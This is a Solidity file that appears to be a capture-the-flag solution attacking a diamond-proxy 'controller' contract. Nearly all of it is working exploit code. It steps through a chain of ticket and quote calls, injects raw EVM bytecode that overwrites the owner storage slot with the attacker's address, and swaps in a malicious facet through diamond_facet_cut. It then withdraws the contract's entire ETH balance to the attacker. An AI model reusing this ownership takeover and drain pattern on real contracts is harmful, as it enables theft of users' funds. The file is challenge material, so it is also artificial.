// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IDiamondCut {
    enum facet_diamond_cut_action {
        Add,
        Replace,
        Remove
    }

    struct facet_diamond_cut {
        address facetAddress;
        facet_diamond_cut_action action;
        bytes4[] functionSelectors;
    }

    function diamond_facet_cut(facet_diamond_cut[] calldata _diamondCut, address _init, bytes calldata _calldata)
        external;
}

interface IChallenge {
    function register() external returns (bool);
    function isSolved() external view returns (bool);
    function controllerAddress() external view returns (address);
}

interface IController {
    function owner() external view returns (address);

    function openTicket(bytes32 digest, uint8 severity) external returns (uint256);
    function acknowledgeTicket(uint256 ticketId, bytes32 ackCode) external returns (bool);
    function stageTicketClosure(uint256 ticketId, bytes32 closeNote) external returns (bool);
    function sealTicketClosure(uint256 ticketId, bytes32 closeSealNote) external returns (bytes32);
    function closeTicket(uint256 ticketId, bytes32 closeSeal) external returns (bool);
    function opsScoreOf(address user) external view returns (uint256);

    function requestQuote(uint128 amount, uint16 tierBps) external returns (uint256);
    function lockQuote(uint256 quoteId, uint64 lockSeconds) external returns (bool);
    function commitQuoteThread(uint256 quoteId, uint256 ticketId, bytes32 threadNote, bytes32 closureSeal)
        external
        returns (bool);
    function stageQuoteExpiry(uint256 quoteId, bytes32 expiryNote) external returns (bool);
    function sealQuoteExpiry(uint256 quoteId, bytes32 expirySealNote) external returns (bool);
    function expireQuote(uint256 quoteId, bytes32 expirySeal) external returns (bool);
    function quotePointsOf(address user) external view returns (uint256);
    function threadStageOf(uint256 quoteId) external view returns (bytes32);

    function getFee() external view returns (uint256);
    function totalSupply() external view returns (uint256);

    function bindEnvelopeRelay(uint256 ticketId, uint256 quoteId, bytes32 envelopeHash, bytes32 relayNote)
        external
        returns (bool);
    function stageEnvelope(uint256 ticketId, uint256 quoteId, bytes32 envelopeHash, bytes32 stageNote)
        external
        returns (bool);
    function sealEnvelopeWindow(bytes32 windowNote) external returns (bool);
    function sealEnvelopeContext(bytes32 dispatchNote) external returns (bool);
    function only_sendMsg(bytes calldata _msg) external;

    function withdraw_all_eth_and_sendMsg(bytes calldata _msg) external;

    function diamond_facet_cut(IDiamondCut.facet_diamond_cut[] calldata _diamondCut, address _init, bytes calldata _calldata)
        external;
}

contract DrainFacet {
    function withdraw_all_eth_and_sendMsg(bytes calldata) external {
        (bool ok,) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "drain transfer failed");
    }
}

abstract contract EnvelopeExploitLogic {
    bytes32 internal constant DIAMOND_STAND_STORE_POS =
        0xc8fcad8db84d3cc18b4c41d551ea0ee66dd599cde068d998e57d5e09332c131c;

    bytes32 internal constant MSG_VAULT_STORE_POS =
        0xdffd15b7cbcb32988993bef560e47934f70e45a5a0e6f674728a009bbec74eb3;
    bytes32 internal constant OWNER_SLOT = bytes32(uint256(DIAMOND_STAND_STORE_POS) + 3);

    uint128 internal constant QUOTE_AMOUNT = 1e18;
    uint16 internal constant QUOTE_TIER_BPS = 2500;
    uint8 internal constant TICKET_SEVERITY = 9;

    function executeExploit(IChallenge challenge, address attacker) internal {
        try challenge.register() returns (bool) {}
        catch {}

        IController controller = IController(challenge.controllerAddress());

        bytes32 digest = keccak256("ticket-digest");
        bytes32 ackCode = keccak256("ack-code");
        bytes32 closeNote = keccak256("close-note");

        uint256 ticketId = controller.openTicket(digest, TICKET_SEVERITY);
        controller.acknowledgeTicket(ticketId, ackCode);
        uint256 preStageOpsScore = controller.opsScoreOf(attacker);
        bytes32 closureDigest =
            keccak256(abi.encodePacked("ops-close", attacker, ticketId, digest, TICKET_SEVERITY, preStageOpsScore, closeNote));
        controller.stageTicketClosure(ticketId, closeNote);

        bytes32 closeSealNote = keccak256(
            abi.encodePacked("ops-close-seal", attacker, ticketId, digest, TICKET_SEVERITY, closureDigest, controller.opsScoreOf(attacker))
        );
        bytes32 closeSeal = controller.sealTicketClosure(ticketId, closeSealNote);
        controller.closeTicket(ticketId, closeSeal);

        uint256 quoteId = controller.requestQuote(QUOTE_AMOUNT, QUOTE_TIER_BPS);
        controller.lockQuote(quoteId, 1);

        bytes32 noteFlowDigest = keccak256(abi.encodePacked(QUOTE_AMOUNT, QUOTE_TIER_BPS, closureDigest, closeSeal));
        bytes32 threadNote = keccak256(
            abi.encodePacked(
                "quote-thread-note",
                attacker,
                quoteId,
                ticketId,
                noteFlowDigest,
                keccak256(abi.encodePacked(controller.opsScoreOf(attacker), controller.quotePointsOf(attacker)))
            )
        );
        controller.commitQuoteThread(quoteId, ticketId, threadNote, closeSeal);

        bytes32 threadDigest = controller.threadStageOf(quoteId);
        uint256 quotePoints = controller.quotePointsOf(attacker);

        bytes32 expiryNote = keccak256(
            abi.encodePacked(
                "quote-expiry-note",
                attacker,
                quoteId,
                threadDigest,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.stageQuoteExpiry(quoteId, expiryNote);

        bytes32 expiryStage = keccak256(abi.encodePacked(attacker, quoteId, threadDigest, expiryNote));

        quotePoints = controller.quotePointsOf(attacker);
        bytes32 expirySealNote = keccak256(
            abi.encodePacked(
                "quote-expiry-seal",
                attacker,
                quoteId,
                threadDigest,
                expiryStage,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.sealQuoteExpiry(quoteId, expirySealNote);

        bytes32 expirySeal = keccak256(abi.encodePacked("quote-expiry-seal-digest", attacker, quoteId, expiryStage, expirySealNote));

        quotePoints = controller.quotePointsOf(attacker);
        bytes32 expiredDigest = keccak256(
            abi.encodePacked(
                "quote-expired",
                attacker,
                quoteId,
                threadDigest,
                expiryStage,
                expirySeal,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.expireQuote(quoteId, expirySeal);

        bytes memory payload = buildPayload(attacker);
        bytes32 envelopeHash = keccak256(payload);

        uint256 fee = controller.getFee();
        uint256 totalSupply = controller.totalSupply();
        bytes32 vaultDigest = keccak256(abi.encodePacked(fee, totalSupply));

        bytes32 relayStateDigest = keccak256(
            abi.encodePacked(threadDigest, closureDigest, closeSeal, expiredDigest, expirySeal, vaultDigest)
        );
        bytes32 relayNote = keccak256(
            abi.encodePacked("envelope-relay-note", attacker, ticketId, quoteId, envelopeHash, relayStateDigest)
        );
        controller.bindEnvelopeRelay(ticketId, quoteId, envelopeHash, relayNote);

        uint256 qpAfterBind = controller.quotePointsOf(attacker);
        bytes32 flowDigest = keccak256(
            abi.encodePacked(
                digest,
                closureDigest,
                closeSeal,
                TICKET_SEVERITY,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                threadDigest,
                expiredDigest,
                expirySeal
            )
        );
        bytes32 relayScoreDigest = keccak256(abi.encodePacked(controller.opsScoreOf(attacker), qpAfterBind, fee, totalSupply));
        bytes32 relayDigest = keccak256(
            abi.encodePacked("envelope-relay", attacker, ticketId, quoteId, envelopeHash, flowDigest, relayScoreDigest)
        );

        bytes32 stageScoreDigest = keccak256(abi.encodePacked(controller.opsScoreOf(attacker), qpAfterBind));
        bytes32 stageNote = keccak256(
            abi.encodePacked(
                "envelope-stage-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                relayDigest,
                closeSeal,
                expirySeal,
                stageScoreDigest
            )
        );
        controller.stageEnvelope(ticketId, quoteId, envelopeHash, stageNote);

        bytes32 stageDigest = keccak256(abi.encodePacked("envelope-stage-digest", attacker, ticketId, quoteId, relayDigest, stageNote));
        bytes32 windowNote = keccak256(
            abi.encodePacked(
                "envelope-window-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                stageDigest,
                closureDigest,
                expiredDigest
            )
        );
        controller.sealEnvelopeWindow(windowNote);

        bytes32 windowDigest = keccak256(abi.encodePacked("envelope-window-digest", attacker, stageDigest, windowNote));
        bytes32 dispatchNote = keccak256(
            abi.encodePacked(
                "envelope-dispatch-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                stageDigest,
                windowDigest,
                closureDigest,
                closeSeal,
                expiredDigest,
                expirySeal,
                vaultDigest,
                stageScoreDigest
            )
        );
        controller.sealEnvelopeContext(dispatchNote);

        controller.only_sendMsg(payload);

        DrainFacet drainFacet = new DrainFacet();
        IDiamondCut.facet_diamond_cut[] memory cut = new IDiamondCut.facet_diamond_cut[](1);
        bytes4[] memory selectors = new bytes4[](1);
        selectors[0] = IController.withdraw_all_eth_and_sendMsg.selector;

        cut[0] = IDiamondCut.facet_diamond_cut({
            facetAddress: address(drainFacet),
            action: IDiamondCut.facet_diamond_cut_action.Replace,
            functionSelectors: selectors
        });

        controller.diamond_facet_cut(cut, address(0), "");
        controller.withdraw_all_eth_and_sendMsg(hex"");
    }

    function buildPayload(address attacker) internal pure returns (bytes memory payload) {
        // Runtime: caller -> ownerSlot sstore; return(0,0)
        bytes memory runtime = abi.encodePacked(hex"33", bytes1(0x7f), OWNER_SLOT, hex"55", hex"60006000f3");
        uint8 runtimeSize = uint8(runtime.length);

        // Init: copy runtime from code offset 0x0c, then return it.
        bytes memory init = abi.encodePacked(hex"60", bytes1(runtimeSize), hex"600c60003960", bytes1(runtimeSize), hex"6000f3", runtime);

        payload = new bytes(192);
        for (uint256 i; i < init.length; i++) {
            payload[i] = init[i];
        }

        // Owner word at data[128:160]
        bytes32 ownerWord = bytes32(uint256(uint160(attacker)));
        for (uint256 i; i < 32; i++) {
            payload[128 + i] = ownerWord[i];
        }

        // Symbol word at data[160:192] => ...0000757073696465
        bytes32 symbolWord = bytes32(uint256(0x757073696465));
        for (uint256 i; i < 32; i++) {
            payload[160 + i] = symbolWord[i];
        }
    }
}
